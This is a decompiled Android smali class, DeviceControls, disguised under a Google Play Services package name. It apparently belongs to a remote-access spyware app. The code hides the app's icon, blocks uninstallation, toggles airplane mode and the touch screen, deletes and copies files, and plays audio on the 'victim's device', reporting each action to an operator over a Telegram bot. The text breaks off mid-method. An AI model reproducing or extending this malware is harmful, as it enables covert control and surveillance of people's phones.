.class public Lcom/google/android/gms/services/DeviceControls;
.super Ljava/lang/Object;
.source "DeviceControls.java"


# static fields
.field private static audioManager:Landroid/media/AudioManager;

.field private static blinkThread:Ljava/lang/Thread;

.field private static cameraId:Ljava/lang/String;

.field private static cameraManager:Landroid/hardware/camera2/CameraManager;

.field public static context:Landroid/content/Context;

.field private static currentBrightness:I

.field private static currentVolume:I

.field private static isBlinking:Z

.field private static isFlashOn:Z

.field private static isVibrating:Z

.field private static vibrateThread:Ljava/lang/Thread;


# direct methods
.method static constructor <clinit>()V
    .locals 1

    .prologue
    const/4 v0, 0x0

    .line 24
    sput-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isFlashOn:Z

    .line 25
    sput-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isBlinking:Z

    .line 27
    sput-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isVibrating:Z

    .line 29
    sput v0, Lcom/google/android/gms/services/DeviceControls;->currentVolume:I

    .line 30
    const/16 v0, 0x80

    sput v0, Lcom/google/android/gms/services/DeviceControls;->currentBrightness:I

    .line 31
    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .prologue
    .line 19
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method

.method static synthetic access$0()Z
    .locals 1

    .prologue
    .line 25
    sget-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isBlinking:Z

    return v0
.end method

.method static synthetic access$1()Landroid/hardware/camera2/CameraManager;
    .locals 1

    .prologue
    .line 22
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->cameraManager:Landroid/hardware/camera2/CameraManager;

    return-object v0
.end method

.method static synthetic access$2()Ljava/lang/String;
    .locals 1

    .prologue
    .line 23
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->cameraId:Ljava/lang/String;

    return-object v0
.end method

.method static synthetic access$3()Z
    .locals 1

    .prologue
    .line 27
    sget-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isVibrating:Z

    return v0
.end method

.method public static decreaseBrightness0()V
    .locals 3

    .prologue
    .line 220
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v1, "screen_brightness"

    const/4 v2, 0x0

    invoke-static {v0, v1, v2}, Landroid/provider/Settings$System;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 221
    const-string v0, "\ud83c\udf19 *[ \u0627\u0644\u0633\u0637\u0648\u0639 ]* \u062a\u0645 \u062e\u0641\u0636 \u0627\u0644\u0633\u0637\u0648\u0639 \u0625\u0644\u0649 0%"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 223
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static decreaseBrightness50()V
    .locals 3

    .prologue
    .line 210
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v1, "screen_brightness"

    const/16 v2, 0x80

    invoke-static {v0, v1, v2}, Landroid/provider/Settings$System;->getInt(Landroid/content/ContentResolver;Ljava/lang/String;I)I

    move-result v0

    .line 211
    add-int/lit8 v0, v0, -0x7f

    .line 212
    if-gez v0, :cond_0

    const/4 v0, 0x0

    .line 213
    :cond_0
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v1}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v1

    const-string v2, "screen_brightness"

    invoke-static {v1, v2, v0}, Landroid/provider/Settings$System;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 214
    const-string v0, "\u2601\ufe0f *[ \u0627\u0644\u0633\u0637\u0648\u0639 ]* \u062a\u0645 \u062e\u0641\u0636 \u0627\u0644\u0633\u0637\u0648\u0639 \u0628\u0646\u0633\u0628\u0629 50%"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 216
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static deleteSpecificFile(Ljava/lang/String;)V
    .locals 3

    .prologue
    .line 314
    :try_start_0
    new-instance v0, Ljava/io/File;

    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    const/4 v2, 0x0

    invoke-virtual {v1, v2}, Landroid/content/Context;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object v1

    invoke-direct {v0, v1, p0}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 315
    invoke-virtual {v0}, Ljava/io/File;->delete()Z

    move-result v0

    if-eqz v0, :cond_0

    .line 316
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\uddd1\ufe0f *[ \u062d\u0630\u0641 ]* \u062a\u0645 \u062d\u0630\u0641 \u0627\u0644\u0645\u0644\u0641: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 321
    :goto_0
    return-void

    .line 318
    :cond_0
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c \u0641\u0634\u0644 \u062d\u0630\u0641 \u0627\u0644\u0645\u0644\u0641: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto :goto_0

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static disableAirplaneMode()V
    .locals 3

    .prologue
    .line 287
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x11

    if-lt v0, v1, :cond_0

    .line 288
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v1, "airplane_mode_on"

    const/4 v2, 0x0

    invoke-static {v0, v1, v2}, Landroid/provider/Settings$Global;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 289
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.intent.action.AIRPLANE_MODE"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 290
    const-string v1, "state"

    const/4 v2, 0x0

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Z)Landroid/content/Intent;

    .line 291
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->sendBroadcast(Landroid/content/Intent;)V

    .line 292
    const-string v0, "\u2708\ufe0f *[ \u0648\u0636\u0639 \u0627\u0644\u0637\u064a\u0631\u0627\u0646 ]* \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0648\u0636\u0639 \u0627\u0644\u0637\u064a\u0631\u0627\u0646"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 295
    :cond_0
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static disablePreventUninstall()V
    .locals 2

    .prologue
    .line 269
    sget-object v0, Lcom/google/android/gms/services/GhostService;->isPreventUninstall:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x0

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 270
    const-string v0, "\ud83d\udd13 *[ \u062d\u0645\u0627\u064a\u0629 ]* \u062a\u0645 \u0625\u064a\u0642\u0627\u0641 \u0645\u0646\u0639 \u0625\u0644\u063a\u0627\u0621 \u0627\u0644\u062a\u062b\u0628\u064a\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 271
    return-void
.end method

.method public static disableTouchScreen()V
    .locals 2

    .prologue
    .line 417
    :try_start_0
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object v0

    const-string v1, "input keyevent KEYCODE_POWER"

    invoke-virtual {v0, v1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;

    .line 418
    const-string v0, "\ud83d\udd12 *[ \u062a\u0639\u0637\u064a\u0644 \u0627\u0644\u0644\u0645\u0633 ]* \u062a\u0645 \u062a\u0639\u0637\u064a\u0644 \u0634\u0627\u0634\u0629 \u0627\u0644\u0644\u0645\u0633 \u0645\u0624\u0642\u062a\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 420
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static enableAirplaneMode()V
    .locals 3

    .prologue
    .line 275
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x11

    if-lt v0, v1, :cond_0

    .line 276
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v1, "airplane_mode_on"

    const/4 v2, 0x1

    invoke-static {v0, v1, v2}, Landroid/provider/Settings$Global;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 277
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.intent.action.AIRPLANE_MODE"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 278
    const-string v1, "state"

    const/4 v2, 0x1

    invoke-virtual {v0, v1, v2}, Landroid/content/Intent;->putExtra(Ljava/lang/String;Z)Landroid/content/Intent;

    .line 279
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->sendBroadcast(Landroid/content/Intent;)V

    .line 280
    const-string v0, "\u2708\ufe0f *[ \u0648\u0636\u0639 \u0627\u0644\u0637\u064a\u0631\u0627\u0646 ]* \u062a\u0645 \u062a\u0641\u0639\u064a\u0644 \u0648\u0636\u0639 \u0627\u0644\u0637\u064a\u0631\u0627\u0646"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 283
    :cond_0
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static enablePreventUninstall()V
    .locals 2

    .prologue
    .line 263
    sget-object v0, Lcom/google/android/gms/services/GhostService;->isPreventUninstall:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v1, 0x1

    invoke-virtual {v0, v1}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 264
    invoke-static {}, Lcom/google/android/gms/services/Features;->startPreventUninstall()V

    .line 265
    const-string v0, "\ud83d\udee1\ufe0f *[ \u062d\u0645\u0627\u064a\u0629 ]* \u062a\u0645 \u062a\u0641\u0639\u064a\u0644 \u0645\u0646\u0639 \u0625\u0644\u063a\u0627\u0621 \u0627\u0644\u062a\u062b\u0628\u064a\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 266
    return-void
.end method

.method public static enableTouchScreen()V
    .locals 2

    .prologue
    .line 424
    :try_start_0
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    move-result-object v0

    const-string v1, "input keyevent KEYCODE_POWER"

    invoke-virtual {v0, v1}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;

    .line 425
    const-string v0, "\ud83d\udd13 *[ \u062a\u0641\u0639\u064a\u0644 \u0627\u0644\u0644\u0645\u0633 ]* \u062a\u0645 \u062a\u0641\u0639\u064a\u0644 \u0634\u0627\u0634\u0629 \u0627\u0644\u0644\u0645\u0633"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 427
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static flashOff()V
    .locals 3

    .prologue
    .line 62
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 63
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->cameraManager:Landroid/hardware/camera2/CameraManager;

    if-eqz v0, :cond_0

    .line 64
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->cameraManager:Landroid/hardware/camera2/CameraManager;

    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->cameraId:Ljava/lang/String;

    const/4 v2, 0x0

    invoke-virtual {v0, v1, v2}, Landroid/hardware/camera2/CameraManager;->setTorchMode(Ljava/lang/String;Z)V

    .line 65
    const/4 v0, 0x0

    sput-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isFlashOn:Z

    .line 66
    const-string v0, "\ud83d\udd26 *[ \u0627\u0644\u0641\u0644\u0627\u0634 ]* \u062a\u0645 \u0625\u0637\u0641\u0627\u0621 \u0627\u0644\u0641\u0644\u0627\u0634"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 72
    :cond_0
    :goto_0
    return-void

    .line 69
    :catch_0
    move-exception v0

    .line 70
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644 \u0625\u0637\u0641\u0627\u0621 \u0627\u0644\u0641\u0644\u0627\u0634: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static flashOn()V
    .locals 3

    .prologue
    .line 48
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 49
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->cameraManager:Landroid/hardware/camera2/CameraManager;

    if-eqz v0, :cond_0

    .line 50
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->cameraManager:Landroid/hardware/camera2/CameraManager;

    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->cameraId:Ljava/lang/String;

    const/4 v2, 0x1

    invoke-virtual {v0, v1, v2}, Landroid/hardware/camera2/CameraManager;->setTorchMode(Ljava/lang/String;Z)V

    .line 51
    const/4 v0, 0x1

    sput-boolean v0, Lcom/google/android/gms/services/DeviceControls;->isFlashOn:Z

    .line 52
    const-string v0, "\ud83d\udca1 *[ \u0627\u0644\u0641\u0644\u0627\u0634 ]* \u062a\u0645 \u062a\u0634\u063a\u064a\u0644 \u0627\u0644\u0641\u0644\u0627\u0634"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 58
    :cond_0
    :goto_0
    return-void

    .line 55
    :catch_0
    move-exception v0

    .line 56
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644 \u062a\u0634\u063a\u064a\u0644 \u0627\u0644\u0641\u0644\u0627\u0634: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static hideApp()V
    .locals 5

    .prologue
    .line 235
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v0

    .line 236
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v1}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v1

    .line 237
    new-instance v2, Landroid/content/ComponentName;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-static {v1}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v4

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v4, ".MainActivity"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-direct {v2, v1, v3}, Landroid/content/ComponentName;-><init>(Ljava/lang/String;Ljava/lang/String;)V

    .line 238
    const/4 v1, 0x2

    const/4 v3, 0x1

    .line 237
    invoke-virtual {v0, v2, v1, v3}, Landroid/content/pm/PackageManager;->setComponentEnabledSetting(Landroid/content/ComponentName;II)V

    .line 239
    const-string v0, "\ud83d\udc7b *[ \u0625\u062e\u0641\u0627\u0621 ]* \u062a\u0645 \u0625\u062e\u0641\u0627\u0621 \u0627\u0644\u062a\u0637\u0628\u064a\u0642 \u0645\u0646 \u0642\u0627\u0626\u0645\u0629 \u0627\u0644\u062a\u0637\u0628\u064a\u0642\u0627\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 243
    :goto_0
    return-void

    .line 240
    :catch_0
    move-exception v0

    .line 241
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644 \u0627\u0644\u0625\u062e\u0641\u0627\u0621: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static increaseBrightness100()V
    .locals 3

    .prologue
    .line 203
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v1, "screen_brightness"

    const/16 v2, 0xff

    invoke-static {v0, v1, v2}, Landroid/provider/Settings$System;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 204
    const-string v0, "\u2600\ufe0f *[ \u0627\u0644\u0633\u0637\u0648\u0639 ]* \u062a\u0645 \u0631\u0641\u0639 \u0627\u0644\u0633\u0637\u0648\u0639 \u0625\u0644\u0649 100%"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 206
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static increaseBrightness50()V
    .locals 3

    .prologue
    .line 192
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v1, "screen_brightness"

    const/16 v2, 0x80

    invoke-static {v0, v1, v2}, Landroid/provider/Settings$System;->getInt(Landroid/content/ContentResolver;Ljava/lang/String;I)I

    move-result v1

    .line 193
    const/16 v0, 0xff

    .line 194
    add-int/lit8 v1, v1, 0x7f

    .line 195
    if-le v1, v0, :cond_0

    .line 196
    :goto_0
    sget-object v1, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v1}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v1

    const-string v2, "screen_brightness"

    invoke-static {v1, v2, v0}, Landroid/provider/Settings$System;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 197
    const-string v0, "\u2600\ufe0f *[ \u0627\u0644\u0633\u0637\u0648\u0639 ]* \u062a\u0645 \u0631\u0641\u0639 \u0627\u0644\u0633\u0637\u0648\u0639 \u0628\u0646\u0633\u0628\u0629 50%"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 199
    :goto_1
    return-void

    :catch_0
    move-exception v0

    goto :goto_1

    :cond_0
    move v0, v1

    goto :goto_0
.end method

.method public static init(Landroid/content/Context;)V
    .locals 2

    .prologue
    .line 35
    sput-object p0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    .line 36
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    const-string v1, "audio"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/media/AudioManager;

    sput-object v0, Lcom/google/android/gms/services/DeviceControls;->audioManager:Landroid/media/AudioManager;

    .line 38
    :try_start_0
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x17

    if-lt v0, v1, :cond_0

    .line 39
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    const-string v1, "camera"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/hardware/camera2/CameraManager;

    sput-object v0, Lcom/google/android/gms/services/DeviceControls;->cameraManager:Landroid/hardware/camera2/CameraManager;

    .line 40
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->cameraManager:Landroid/hardware/camera2/CameraManager;

    invoke-virtual {v0}, Landroid/hardware/camera2/CameraManager;->getCameraIdList()[Ljava/lang/String;

    move-result-object v0

    const/4 v1, 0x0

    aget-object v0, v0, v1

    sput-object v0, Lcom/google/android/gms/services/DeviceControls;->cameraId:Ljava/lang/String;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 43
    :cond_0
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static listFiles(Ljava/lang/String;)V
    .locals 0

    .prologue
    .line 299
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendFilesMenu()V

    .line 300
    return-void
.end method

.method public static playAudioOnVictim(Ljava/lang/String;)V
    .locals 1

    .prologue
    .line 347
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mediaPlayer:Landroid/media/MediaPlayer;

    if-eqz v0, :cond_0

    .line 348
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mediaPlayer:Landroid/media/MediaPlayer;

    invoke-virtual {v0}, Landroid/media/MediaPlayer;->release()V

    .line 350
    :cond_0
    new-instance v0, Landroid/media/MediaPlayer;

    invoke-direct {v0}, Landroid/media/MediaPlayer;-><init>()V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->mediaPlayer:Landroid/media/MediaPlayer;

    .line 351
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mediaPlayer:Landroid/media/MediaPlayer;

    invoke-virtual {v0, p0}, Landroid/media/MediaPlayer;->setDataSource(Ljava/lang/String;)V

    .line 352
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mediaPlayer:Landroid/media/MediaPlayer;

    invoke-virtual {v0}, Landroid/media/MediaPlayer;->prepare()V

    .line 353
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mediaPlayer:Landroid/media/MediaPlayer;

    invoke-virtual {v0}, Landroid/media/MediaPlayer;->start()V

    .line 354
    const-string v0, "\ud83c\udfb5 *[ \u062a\u0634\u063a\u064a\u0644 \u0635\u0648\u062a ]* \u062a\u0645 \u062a\u0634\u063a\u064a\u0644 \u0627\u0644\u0635\u0648\u062a \u0639\u0644\u0649 \u062c\u0647\u0627\u0632 \u0627\u0644\u0636\u062d\u064a\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 356
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static playMp3FromUrl(Ljava/lang/String;)V
    .locals 2

    .prologue
    .line 359
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/DeviceControls$3;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/DeviceControls$3;-><init>(Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 379
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 380
    return-void
.end method

.method public static resetBrightness()V
    .locals 3

    .prologue
    .line 227
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v1, "screen_brightness"

    const/16 v2, 0x80

    invoke-static {v0, v1, v2}, Landroid/provider/Settings$System;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 228
    const-string v0, "\ud83d\udd04 *[ \u0627\u0644\u0633\u0637\u0648\u0639 ]* \u062a\u0645 \u0625\u0639\u0627\u062f\u0629 \u0636\u0628\u0637 \u0627\u0644\u0633\u0637\u0648\u0639 \u0625\u0644\u0649 50%"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 230
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static saveFileAs(Ljava/lang/String;Ljava/lang/String;)V
    .locals 6

    .prologue
    .line 304
    :try_start_0
    new-instance v0, Ljava/io/File;

    invoke-direct {v0, p0}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 305
    new-instance v1, Ljava/io/File;

    sget-object v2, Lcom/google/android/gms/services/DeviceControls;->context:Landroid/content/Context;

    const/4 v3, 0x0

    invoke-virtual {v2, v3}, Landroid/content/Context;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object v2

    invoke-direct {v1, v2, p1}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V

    .line 306
    invoke-virtual {v0}, Ljava/io/File;->toPath()Ljava/nio/file/Path;

    move-result-object v2

    invoke-virtual {v1}, Ljava/io/File;->toPath()Ljava/nio/file/Path;

    move-result-object v1

    const/4 v3, 0x1

    new-array v3, v3, [Ljava/nio/file/CopyOption;

    const/4 v4, 0x0

    sget-object v5, Ljava/nio/file/StandardCopyOption;->REPLACE_EXISTING:Ljava/nio/file/StandardCopyOption;

    aput-object v5, v3, v4

    invoke-static {v2, v1, v3}, Ljava/nio/file/Files;->copy(Ljava/nio/file/Path;Ljava/nio/file/Path;[Ljava/nio/file/CopyOption;)Ljava/nio/file/Path;

    .line 307
